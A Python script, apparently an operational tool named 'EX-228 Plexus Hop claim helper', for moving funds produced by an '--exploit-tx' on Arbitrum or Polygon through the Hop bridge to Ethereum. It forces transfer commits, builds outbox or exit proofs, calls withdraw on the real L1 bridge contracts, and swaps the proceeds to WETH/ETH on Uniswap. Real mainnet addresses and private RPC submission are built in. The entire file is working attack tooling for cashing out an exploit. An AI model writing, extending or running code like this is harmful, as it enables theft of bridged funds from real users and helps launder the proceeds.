#!/usr/bin/env python3
"""EX-228 Plexus Hop claim helper.

Default mode is a read-only plan (no keys required beyond --send).
--send signs locally with PRIVATE_KEY from env and submits to the configured RPC.
No secret is ever printed or written to disk.

Stages:
  commit  --chain arb|polygon --token USDT|USDC [--send]
  claim   --chain arb|polygon --token USDT|USDC --exploit-tx 0x.. --commit-tx 0x.. [--send] [--wait 0]
  swap    --token USDT|USDC [--send] [--unwrap]

Environment names:
  ARB_RPC, POLY_RPC, ETH_RPC, ARB_PRIVATE_RPC_URL, POLY_PRIVATE_RPC_URL, L1_PRIVATE_RPC_URL
  PRIVATE_KEY (only for --send), RECIPIENT (optional override)
"""
import argparse, json, os, sys, time
from decimal import Decimal

from eth_abi import decode
from eth_utils import keccak, to_checksum_address
from web3 import Web3

# chain / contract constants
RPC_DEFAULTS = {
    "arb": "https://arbitrum-one.public.blastapi.io",
    "polygon": "https://polygon.drpc.org",
    "eth": "https://ethereum-rpc.publicnode.com",
}
CHAIN_RPC_ENV = {"arb": "ARB_RPC", "polygon": "POLY_RPC", "eth": "ETH_RPC"}
CHAIN_PRIVATE_ENV = {"arb": "ARB_PRIVATE_RPC_URL", "polygon": "POLY_PRIVATE_RPC_URL", "eth": "L1_PRIVATE_RPC_URL"}

CFG = {
    "arb": {
        "chain_id": 42161,
        "diamond": "0x959AD92eaDD9e166FC98F504524458B9b68e9090",
        "bridge": "0x72209Fe68386b37A40d6bCA04f78356fd342491f",
        "proxy": None,
        "bridge_name": "Hop L2_ArbitrumBridge (USDT)",
    },
    "polygon": {
        "chain_id": 137,
        "diamond": "0xE5F17F9dFb6d229619C9B36df5eFE38C439bA509",
        "proxy": {"USDT": "0x73c657d54e8512e59c691ea38a3fa17a5e838c4c", "USDC": "0xf8024972590cad31c47c41371ff5c98956311747"},
        "bridge": {"USDT": "0x6c9a1ACF73bd85463A46B0AFc076FBdf602b690B", "USDC": "0x25D8039bB044dC227f741a9e381CA4cEAE2E6aE8"},
        "bridge_name": "Hop L2_PolygonBridge",
    },
}
L1_BRIDGE = {"USDT": "0x3E4a3a4796d16c0Cd582C382691998f7c06420B6", "USDC": "0x3666f603cc164936c1b87e207f36beba4ac5f18a"}
L1_WRAPPER = {
    "polygon": {"USDT": "0x1cd391bd1d915d189de162f0f1963c07e60e4cd6", "USDC": "0x1e1607db33d38715544e595a5d8f94557c487dfa"},
}
TOKEN = {
    ("arb", "USDT"): "0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9",
    ("polygon", "USDT"): "0xc2132D05D31c914a87C6611C10748AEb04B58e8F",
    ("polygon", "USDC"): "0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174",
}

ARB_ROLLUP = "0x4dceb440657f21083db8add07665f8ddbe1dcfc0"
ARB_OUTBOX = "0x0b9857ae2d4a3dbe74ffe1d7df045bb7f96e4840"
ARB_SYS = "0x0000000000000000000000000000000000000064"
NODE_INTERFACE = "0x00000000000000000000000000000000000000C8"
L2TO_L1_TOPIC = "0x" + keccak(text="L2ToL1Tx(address,address,uint256,uint256,uint256,uint256,uint256,uint256,bytes)").hex()
TRANSFER_SENT_TOPIC = "0x" + keccak(text="TransferSent(bytes32,uint256,address,uint256,bytes32,uint256,uint256,uint256,uint256)").hex()
ASSERTION_CONFIRMED_TOPIC = "0x" + keccak(text="AssertionConfirmed(bytes32,bytes32,bytes32)").hex()
MESSAGE_SENT_TOPIC = "0x8c5261668696ce22758910d05bab8f186d6eb247ceac2af2e82c7dc17669b036"
POLY_PROOF_URL = "https://proof-generator.polygon.technology/api/v1/matic/exit-payload/{tx}?eventSignature={sig}"


def rpc_url(chain):
    return os.environ.get(CHAIN_RPC_ENV[chain], RPC_DEFAULTS[chain])


def send_url(chain):
    return os.environ.get(CHAIN_PRIVATE_ENV[chain], rpc_url(chain))


def w3(chain):
    return Web3(Web3.HTTPProvider(rpc_url(chain), request_kwargs={"timeout": 90, "headers": {"User-Agent": "Mozilla/5.0"}}))


def account():
    key = os.environ.get("PRIVATE_KEY")
    if not key:
        raise SystemExit("PRIVATE_KEY env required for signing")
    return Web3().eth.account.from_key(key)


def checksum(a):
    return Web3.to_checksum_address(a)

def _hx(v):
    return "0x" + bytes(v).hex()


def token_addr(chain, token):
    return checksum(TOKEN[(chain, token)])


def bridge_addr(chain, token):
    if chain == "arb":
        return checksum(CFG["arb"]["bridge"])
    return checksum(CFG["polygon"]["bridge"][token])


def proxy_addr(token):
    return checksum(CFG["polygon"]["proxy"][token])


def _int(x):
    return int(x, 16) if isinstance(x, str) and x.startswith("0x") else int(x)


def send_tx(chain, fn, value=0, gas_buffer=1.25):
    acct = account()
    w = Web3(Web3.HTTPProvider(send_url(chain), request_kwargs={"timeout": 90, "headers": {"User-Agent": "Mozilla/5.0"}}))
    tx = fn.build_transaction({"from": acct.address, "value": value, "nonce": w.eth.get_transaction_count(acct.address)})
    try:
        est = fn.estimate_gas({"from": acct.address, "value": value})
        tx["gas"] = int(est * gas_buffer) + 20000
    except Exception:
        tx.setdefault("gas", 1500000)
    # legacy gas price is broadly accepted on these chains; set explicitly
    tx["gasPrice"] = w.eth.gas_price
    # remove keys build_transaction may add that some RPCs reject
    tx.pop("chainId", None)
    signed = acct.sign_transaction(tx)
    raw = getattr(signed, "raw_transaction", None) or getattr(signed, "rawTransaction")
    h = w.eth.send_raw_transaction(raw)
    print("sent", h.hex() if isinstance(h, bytes) else h, "chain", chain)
    rec = w.eth.wait_for_transaction_receipt(h, timeout=600)
    if rec.status != 1:
        raise SystemExit(f"tx reverted: {h.hex()}")
    return rec


def find_transfer_sent(receipt, bridge, chain_id, recipient):
    for log in receipt.logs:
        if log.address.lower() != bridge.lower():
            continue
        if not log.topics or _hx(log.topics[0]) != TRANSFER_SENT_TOPIC:
            continue
        topics = log.topics
        t_chain = int.from_bytes(topics[2], "big")
        t_recip = "0x" + topics[3].hex()[-40:]
        if t_chain != chain_id or t_recip.lower() != recipient.lower():
            continue
        data = bytes(log.data)
        amount, nonce, bonder_fee, index, min_out, deadline = decode(
            ["uint256", "bytes32", "uint256", "uint256", "uint256", "uint256"], data
        )
        return {
            "transfer_id": _hx(topics[1]),
            "chain_id": t_chain,
            "recipient": checksum(t_recip),
            "amount": amount,
            "transfer_nonce": "0x" + nonce.hex(),
            "bonder_fee": bonder_fee,
            "index": index,
            "amount_out_min": min_out,
            "deadline": deadline,
            "tx_hash": log.transactionHash.hex(),
        }
    raise SystemExit("TransferSent event not found in exploit receipt")


def pending_amount(chain, token, dst_chain_id=1):
    w = w3(chain)
    br = bridge_addr(chain, token)
    abi = [{"name": "pendingAmountForChainId", "type": "function", "stateMutability": "view",
            "inputs": [{"type": "uint256"}], "outputs": [{"type": "uint256"}]}]
    return w.eth.contract(address=br, abi=abi).functions.pendingAmountForChainId(dst_chain_id).call()


def cmd_commit(args):
    if args.chain == "polygon":
        proxy = proxy_addr(args.token)
        abi = [{"name": "commitTransfers", "type": "function", "stateMutability": "nonpayable",
                "inputs": [{"type": "uint256"}], "outputs": []}]
        fn = w3("polygon").eth.contract(address=proxy, abi=abi).functions.commitTransfers(1)
        target = proxy
    else:
        br = bridge_addr("arb", "USDT")
        abi = [{"name": "commitTransfers", "type": "function", "stateMutability": "nonpayable",
                "inputs": [{"type": "uint256"}], "outputs": []}]
        fn = w3("arb").eth.contract(address=br, abi=abi).functions.commitTransfers(1)
        target = br
    if args.send:
        rec = send_tx(args.chain, fn)
        print("commit_tx", rec.transactionHash.hex())
    else:
        print("DRY-RUN commit target", target, "chain", args.chain)
        try:
            print("simulation ok, ret", fn.call())
        except Exception as e:
            print("simulation error", e)


def _latest_confirmed(w):
    latest = w.eth.block_number
    # event AssertionConfirmed(bytes32 indexed assertionHash, bytes32 blockHash, bytes32 sendRoot)
    logs = []
    step = 2000
    for i in range(40):
        hi = latest - i * step
        if hi < 0:
            break
        lo = max(0, hi - step + 1)
        try:
            logs = w.eth.get_logs({"address": checksum(ARB_ROLLUP), "fromBlock": lo, "toBlock": hi, "topics": [ASSERTION_CONFIRMED_TOPIC]})
        except Exception:
            logs = []
        if logs:
            break
    if not logs:
        raise SystemExit("no recent AssertionConfirmed log found in last 80000 L1 blocks")
    l = logs[-1]
    block_hash = bytes(l["data"][0:32])
    send_root = bytes(l["data"][32:64])
    assertion = "0x" + l["topics"][1].hex()[-64:]
    return assertion, block_hash, send_root, l["blockNumber"]


def _node_proof(chain, size, position):
    w = w3(chain)
    abi = [{"name": "constructOutboxProof", "type": "function", "stateMutability": "view",
            "inputs": [{"type": "uint64"}, {"type": "uint64"}],
            "outputs": [{"type": "bytes32"}, {"type": "bytes32"}, {"type": "bytes32[]"}]}]
    c = w.eth.contract(address=checksum(NODE_INTERFACE), abi=abi)
    return c.functions.constructOutboxProof(int(size), int(position)).call()


def withdraw_args(tr):
    return [tr["recipient"], tr["amount"], tr["transfer_nonce"], tr["bonder_fee"], 0, 0,
            tr["transfer_id"], tr["amount"], 0, [], 1]


def withdraw_l1(chain, token, tr, send):
    w = w3("eth")
    br = checksum(L1_BRIDGE[token])
    abi = [{"name": "withdraw", "type": "function", "stateMutability": "nonpayable",
            "inputs": [
                {"type": "address"}, {"type": "uint256"}, {"type": "bytes32"}, {"type": "uint256"},
                {"type": "uint256"}, {"type": "uint256"}, {"type": "bytes32"}, {"type": "uint256"},
                {"type": "uint256"}, {"type": "bytes32[]"}, {"type": "uint256"}],
            "outputs": []}]
    fn = w.eth.contract(address=br, abi=abi).functions.withdraw(*withdraw_args(tr))
    if send:
        rec = send_tx("eth", fn)
        print("withdraw_tx", rec.transactionHash.hex())
    else:
        print("DRY-RUN L1 withdraw", token, "bridge", br, "transferId", tr["transfer_id"])


def cmd_claim(args):
    chain = args.chain
    token = args.token
    w = w3(chain)
    br = bridge_addr(chain, token)
    acct = None if args.recipient else account()
    recipient = checksum(args.recipient) if args.recipient else account().address
    exp_rec = w.eth.get_transaction_receipt(args.exploit_tx)
    tr = find_transfer_sent(exp_rec, br, 1, recipient)
    print("TransferSent", json.dumps(tr, indent=1))
    if chain == "arb":
        # commit tx must exist; find L2ToL1Tx emitted by ArbSys during commit
        com_rec = w.eth.get_transaction_receipt(args.commit_tx)
        l2tx = None
        for log in com_rec.logs:
            if log.address.lower() == ARB_SYS.lower() and log.topics and _hx(log.topics[0]) == L2TO_L1_TOPIC:
                l2tx = log
                break
        if l2tx is None:
            raise SystemExit("L2ToL1Tx event not found in commit tx (was commit mined?)")
        position = int.from_bytes(l2tx.topics[3], "big")
        dest = "0x" + l2tx.topics[1].hex()[-40:]
        send_hash = l2tx.topics[2]
        caller, arb_block, eth_block, ts, callvalue, data = decode(
            ["address", "uint256", "uint256", "uint256", "uint256", "bytes"], bytes(l2tx.data)
        )
        print("L2ToL1Tx position", position, "hash", _hx(send_hash), "arbBlock", arb_block, "ethBlock", eth_block)
        w1 = w3("eth")
        assertion, block_hash, send_root, l1blk = _latest_confirmed(w1)
        print("latest confirmed assertion", assertion, "L1 block", l1blk, "sendRoot", _hx(send_root))
        # fetch Arbitrum block by confirmed blockHash
        arb_block_obj = w.eth.get_block(_hx(block_hash))
        send_count = _int(arb_block_obj.get("sendCount", 0))
        print("confirmed block sendCount", send_count, "block", int(arb_block_obj["number"]))
        if send_count <= position:
            raise SystemExit(f"message position {position} not yet covered by confirmed sendCount {send_count}")
        own_block = w.eth.get_block(arb_block)
        if _int(own_block.get("sendCount", 0)) <= position:
            raise SystemExit("unexpected sendCount")
        # obtain proof using confirmed block sendCount
        send_leaf, root, proof = _node_proof("arb", send_count, position)
        print("outbox proof root", _hx(root), "proof_len", len(proof), "matches_sendRoot", bytes(root) == bytes(send_root))
        out_abi = [{"name": "roots", "type": "function", "stateMutability": "view",
                    "inputs": [{"type": "bytes32"}], "outputs": [{"type": "bytes32"}]},
                   {"name": "executeTransaction", "type": "function", "stateMutability": "nonpayable",
                    "inputs": [{"type": "bytes32[]"}, {"type": "uint256"}, {"type": "address"}, {"type": "address"},
                               {"type": "uint256"}, {"type": "uint256"}, {"type": "uint256"}, {"type": "uint256"}, {"type": "bytes"}],
                    "outputs": []}]
        out = w1.eth.contract(address=checksum(ARB_OUTBOX), abi=out_abi)
        print("outbox root registered", _hx(out.functions.roots(bytes(send_root)).call()))
        exec_fn = out.functions.executeTransaction([bytes(x) for x in proof], position, checksum(caller), checksum(dest),
                                                  arb_block, eth_block, ts, callvalue, bytes(data))
        if args.send:
            rec = send_tx("eth", exec_fn)
            print("outbox_tx", rec.transactionHash.hex())
            withdraw_l1(chain, token, tr, True)
        else:
            print("DRY-RUN outbox executeTransaction, l2Sender", caller, "l1Dest", dest, "data_bytes", len(data))
            print("calldata", exec_fn._encode_transaction_data())
            withdraw_l1(chain, token, tr, False)
    else:
        # Polygon: wait for proof API checkpoint, then wrapper.receiveMessage(payload)
        import urllib.request, urllib.parse
        url = POLY_PROOF_URL.format(tx=args.commit_tx, sig=MESSAGE_SENT_TOPIC)
        payload = None
        deadline = time.time() + max(0, args.wait)
        while True:
            try:
                with urllib.request.urlopen(urllib.request.Request(url, headers={"user-agent": "Mozilla/5.0"}), timeout=30) as f:
                    d = json.load(f)
                payload = d.get("result")
                if payload:
                    break
            except Exception as e:
                last = str(e)
            if time.time() >= deadline:
                raise SystemExit(f"Polygon exit payload not ready yet (no checkpoint/proof): {last if 'last' in dir() else 'try again later'}")
            print("checkpoint/proof not ready; retry in 60s", flush=True)
            time.sleep(60)
        wrapper = checksum(L1_WRAPPER["polygon"][token])
        w1 = w3("eth")
        abi = [{"name": "receiveMessage", "type": "function", "stateMutability": "nonpayable",
                "inputs": [{"type": "bytes"}], "outputs": []}]
        fn = w1.eth.contract(address=wrapper, abi=abi).functions.receiveMessage(bytes.fromhex(payload[2:]))
        print("polygon wrapper", wrapper, "payload_bytes", (len(payload) - 2) // 2)
        if args.send:
            rec = send_tx("eth", fn)
            print("receiveMessage_tx", rec.transactionHash.hex())
            withdraw_l1(chain, token, tr, True)
        else:
            print("DRY-RUN wrapper.receiveMessage payload length", len(payload))
            withdraw_l1(chain, token, tr, False)


def cmd_swap(args):
    # Uniswap V3 SwapRouter old deployment; exactInputSingle with deadline
    router = checksum("0xE592427A0AEce92De3Edee1F18E0157C05861564")
    weth = checksum("0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2")
    erc20_abi = [{"name": "balanceOf", "type": "function", "stateMutability": "view", "inputs": [{"type": "address"}], "outputs": [{"type": "uint256"}]},
                 {"name": "allowance", "type": "function", "stateMutability": "view", "inputs": [{"type": "address"}, {"type": "address"}], "outputs": [{"type": "uint256"}]},
                 {"name": "approve", "type": "function", "stateMutability": "nonpayable", "inputs": [{"type": "address"}, {"type": "uint256"}], "outputs": [{"type": "bool"}]}]
    w = w3("eth")
    acct = account() if args.send else None
    who = acct.address if acct else (checksum(args.recipient) if args.recipient else checksum("0x000000000000000000000000000000000000dEaD"))
    tin = checksum({"USDT": "0xdAC17F958D2ee523a2206206994597C13D831ec7", "USDC": "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48"}[args.token])
    w3_ = w3("eth")
    bal = w3_.eth.contract(address=tin, abi=erc20_abi).functions.balanceOf(who).call()
    if bal == 0:
        raise SystemExit("no token balance for recipient")
    if not args.send:
        print("DRY-RUN swap full balance", bal, args.token, "-> WETH via Uniswap V3 fee 100, recipient", who)
        return
    token_c = w3_.eth.contract(address=tin, abi=erc20_abi)
    if token_c.functions.allowance(acct.address, router).call() < bal:
        send_tx("eth", token_c.functions.approve(router, 2**256 - 1))
    r_abi = [{"name": "exactInputSingle", "type": "function", "stateMutability": "payable",
              "inputs": [{"type": "tuple", "components": [
                  {"type": "address", "name": "tokenIn"}, {"type": "address", "name": "tokenOut"},
                  {"type": "uint24", "name": "fee"}, {"type": "address", "name": "recipient"},
                  {"type": "uint256", "name": "deadline"}, {"type": "uint256", "name": "amountIn"},
                  {"type": "uint256", "name": "amountOutMinimum"}, {"type": "uint160", "name": "sqrtPriceLimitX96"}]}],
              "outputs": [{"type": "uint256"}]}]
    router_c = w3_.eth.contract(address=router, abi=r_abi)
    fn = router_c.functions.exactInputSingle((tin, weth, 100, acct.address, int(time.time()) + 900, bal, 0, 0))
    rec = send_tx("eth", fn)
    print("swap_tx", rec.transactionHash.hex())
    if args.unwrap:
        weth_abi = [{"name": "balanceOf", "type": "function", "stateMutability": "view", "inputs": [{"type": "address"}], "outputs": [{"type": "uint256"}]},
                    {"name": "withdraw", "type": "function", "stateMutability": "nonpayable", "inputs": [{"type": "uint256"}], "outputs": []}]
        wc = w3_.eth.contract(address=weth, abi=weth_abi)
        wb = wc.functions.balanceOf(acct.address).call()
        rec2 = send_tx("eth", wc.functions.withdraw(wb))
        print("unwrap_tx", rec2.transactionHash.hex())


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)
    for name in ("commit", "claim"):
        p = sub.add_parser(name)
        p.add_argument("--chain", choices=["arb", "polygon"], required=True)
        p.add_argument("--token", choices=["USDT", "USDC"], required=True)
        p.add_argument("--send", action="store_true")
        if name == "claim":
            p.add_argument("--exploit-tx", required=True)
            p.add_argument("--commit-tx", required=True)
            p.add_argument("--recipient", default=None)
            p.add_argument("--wait", type=int, default=0)
    p = sub.add_parser("swap")
    p.add_argument("--token", choices=["USDT", "USDC"], required=True)
    p.add_argument("--send", action="store_true")
    p.add_argument("--unwrap", action="store_true")
    p.add_argument("--recipient", default=None)
    args = ap.parse_args()
    if args.cmd == "commit":
        cmd_commit(args)
    elif args.cmd == "claim":
        cmd_claim(args)
    elif args.cmd == "swap":
        cmd_swap(args)


if __name__ == "__main__":
    main()
